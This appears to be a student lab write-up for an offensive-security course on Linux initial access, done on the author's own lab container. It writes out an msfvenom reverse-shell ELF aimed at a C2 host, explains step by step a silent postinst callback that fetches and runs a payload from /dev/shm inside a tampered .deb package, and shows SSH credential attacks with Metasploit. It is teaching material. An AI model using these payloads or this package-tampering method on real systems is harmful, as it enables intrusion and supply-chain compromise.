# SEC-335 Module: Initial Access on Linux
 
In this lab I took the initial-access techniques we built against Windows in earlier modules and ported them to Linux. Working only on my own assigned lab container, I opened three footholds: a backdoored ELF application caught over Meterpreter, a tampered `.deb` package that calls back on install, and credential reuse over SSH with Metasploit's `ssh_login`. All work stayed inside the shared-host ground rules, and I reverted every change before submitting.
 
**Target:** my assigned container `ws-NN` (replace with your number)
**C2 host:** my Kali VM at `192.168.77.60`
**Lab server:** `192.168.77.50`
**Accounts used:** course accounts (sudo: `tcarpenter`, `rnovelli`, `nkatz`), shared lab password
**Techniques covered:** ELF payload delivery, Debian package tampering (`postinst`), SSH credential reuse
 
## Lesson 1: The lab and ground rules
 
All 25 containers run on one shared host, reachable through a single jump host with a port-per-container mapping. Before any attack work I brought my container, the lab server, and my Kali VM onto the same private EasyTier network.
 
Install EasyTier:
 
```bash
curl -fsSL "https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true" | sudo bash -s install
```
 
Stop and remove the service the installer sets up, so I can drop in the course service file:
 
```bash
sudo systemctl stop easytier@.service
sudo systemctl disable easytier@.service
sudo systemctl remove easytier@.service
sudo rm -f /etc/systemd/system/easytier@.service
```
 
Copy my course service file into place (filename is mine — `duane-dunston-easytier.service` is the lab example), reload systemd, enable, and start it:
 
```bash
sudo cp duane-dunston-easytier.service /etc/systemd/system/easytier.service
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service
```
 
Then confirm three peers were up:
 
```bash
sudo easytier-cli peer
```
 
| ipv4 | hostname | role |
|------|----------|------|
| 192.168.77.50 | lab server | Week 7 / Week 9 server |
| 192.168.77.60 | kali | my C2 host |
| 192.168.77.xx | ws-NN | my container |
 
I also confirmed `sshd` was running on Kali so the credential-reuse task later had a listener to hit:
 
```bash
ps -ef | grep sshd
```
 
If it isn't installed/enabled (no `sshd: /usr/sbin/sshd -D [listener]` line), install and start it, then re-check with the `ps` command above:
 
```bash
sudo apt update
sudo apt install openssh-server
sudo systemctl enable ssh
sudo systemctl start ssh
```
 
**Ground rules I worked under:** stay on my own container, never touch the host or a classmate's system, and keep every payload small and one-shot — write once, exit, no loops, no resource exhaustion. Initial access is the kill-chain stage that earns the first foothold; everything after (enumeration, privesc, persistence) starts from it.
 
<!-- screenshot: easytier-cli peer output showing three peers -->
 
## Lesson 2: Backdoor an application (ELF)
 
The Windows lab used `msfvenom -f exe`; the only change on Linux is the format flag, because ELF is Linux's native executable format the way PE is Windows'.
 
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp \
  LHOST=192.168.77.60 LPORT=<C2_PORT> -f elf -o backdoor
```
 
Flow, unchanged from the Windows version: generate the payload, stage it on the C2 host with `python3 -m http.server`, pull and execute it on `ws-NN`, and catch the session in my handler.
 
**Deliverable:** screenshot of `hostname` run inside the Meterpreter session.
 
<!-- screenshot: meterpreter session with hostname output -->
 
### Which commands cross over
 
Linux Meterpreter and Windows Meterpreter share a name and little else. I ran the six enumeration commands from the Windows lab against the Linux session and recorded what happened.
 
| Meterpreter command | Worked on Linux? (Y/N) | Notes |
|---------------------|:----------------------:|-------|
| `sysinfo` | | |
| `getuid` | | |
| `ps` | | |
| `ifconfig` / `ipconfig` | | |
| `getsystem` | | |
| `hashdump` | | |
 
<!-- fill each row with Y/N and what you observed -->
 
## Lesson 3: Backdoor a .deb package
 
Debian packages can carry maintainer scripts that `dpkg` runs at install time, and `postinst` runs **as root** after files are unpacked — which is why a tampered package is good cover. I used a real application package (Wave Terminal, `waveterm-linux-amd64-0.14.5.deb`) and added a callback to its post-install script on my own container.
 
**Unpack** the package into a directory tree (`DEBIAN/` holds the control files and maintainer scripts; everything else is the filesystem payload):
 
```bash
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5
cd waveterm-linux-amd64-0.14.5/DEBIAN/
ls
```
 
**Stage** the payload on the C2 host, base64-encoded so it crosses the network as text:
 
```bash
# on the C2 host
base64 backdoor > y.b
python3 -m http.server 4000
```
 
**Append** the callback line to `postinst`. The line has to return immediately and stay silent so the install looks normal — each piece has a job:
 
- `curl --silent http://192.168.77.60:4000/y.b` pulls the encoded payload from the C2; `2>/dev/null` drops curl's errors.
- `base64 -d > /dev/shm/runrun` decodes straight to a file, so no raw binary sits in a staging dir.
- `/dev/shm` is tmpfs (RAM-backed) — the file never touches disk and clears on reboot, which is what makes it a *fileless* drop.
- `chmod +x` makes it runnable; `>/dev/null 2>&1` hides its output (stdout redirected first, then stderr follows it).
- the trailing `&` backgrounds the chain so `postinst` finishes right away.
**Back up** the clean package, since rebuilding overwrites the original name:
 
```bash
cd ../../
mv waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5.deb.bk
```
 
**Rebuild** (takes a few minutes), start the Metasploit listener, then **install** and watch for the callback:
 
```bash
dpkg-deb -b waveterm-linux-amd64-0.14.5
sudo dpkg -i waveterm-linux-amd64-0.14.5.deb
```
 
If nothing comes back, the silent line is the first suspect — a wrong URL or port fails quietly by design, so I tested the `curl` part by hand before blaming the handler.
 
**Clean up** after the test:
 
```bash
sudo rm -f /dev/shm/runrun
```
 
**Deliverable:** video of installing the `.deb` and the session connecting back to the C2.
 
<!-- video link: deb install + callback -->
 
## Lesson 4: Stolen credentials (ssh_login)
 
Password reuse is a quiet way in — people repeat credentials across accounts and machines. This task plays that role against my own container with the course account I already hold. The tooling is a choice; Metasploit's `auxiliary/scanner/ssh/ssh_login` automates host + port + credential SSH attempts.
 
I loaded the module, ran `show options` first (most failed runs are an unset value), set `RHOSTS`, the SSH port, `USERNAME`, and `PASSWORD`, then ran it and confirmed a session opened.
 
```
use auxiliary/scanner/ssh/ssh_login
show options
set RHOSTS <ws-NN host>
set RPORT <ssh port>
set USERNAME <course user>
set PASSWORD <lab password>
run
sessions
```
 
**Deliverable:** screenshot of the `sessions` output.
 
<!-- screenshot: sessions list showing the ssh_login session -->
 
## Lesson 5: Verify, document, clean up
 
I worked down the checklist before writing anything up — every row true on my own container.
 
| Check | Command / action | Expected result |
|-------|------------------|-----------------|
| ELF payload session | Meterpreter from Lesson 2 | Session open on `ws-NN` |
| Enumeration table | Lesson 2 table | Six rows filled with Y/N + notes |
| Backdoored `.deb` | Install output + C2 handler | Install silent, session arrives |
| `ssh_login` session | Module from Lesson 4 | Shell/session as a course user |
| Payload removed | `sudo rm -f /dev/shm/runrun` | No `runrun` under `/dev/shm` |
| No strays | `ps aux` on the container | No leftover payload processes |
 
**Teardown:** removed the payload file, closed all sessions, stopped the handler, and reinstalled the clean package from `.deb.bk` so the container was back to its original state before I handed it in.
 
## Deliverables
 
| # | Deliverable | Where |
|---|-------------|-------|
| 1 | `hostname` via Meterpreter (Lesson 2) | screenshot above |
| 2 | Enumeration cross-over table | Lesson 2 table |
| 3 | `.deb` install + C2 callback | video above |
| 4 | `ssh_login` sessions output | screenshot above |
| 5 | Clean container (payload removed, package reverted) | Lesson 5 checklist |
 
## Reflection
 
<!-- A few sentences: which foothold was most reliable, what differed from the Windows versions
(especially which Meterpreter commands didn't cross over), and what the silent postinst taught you
about why package tampering is hard to spot at install time. -->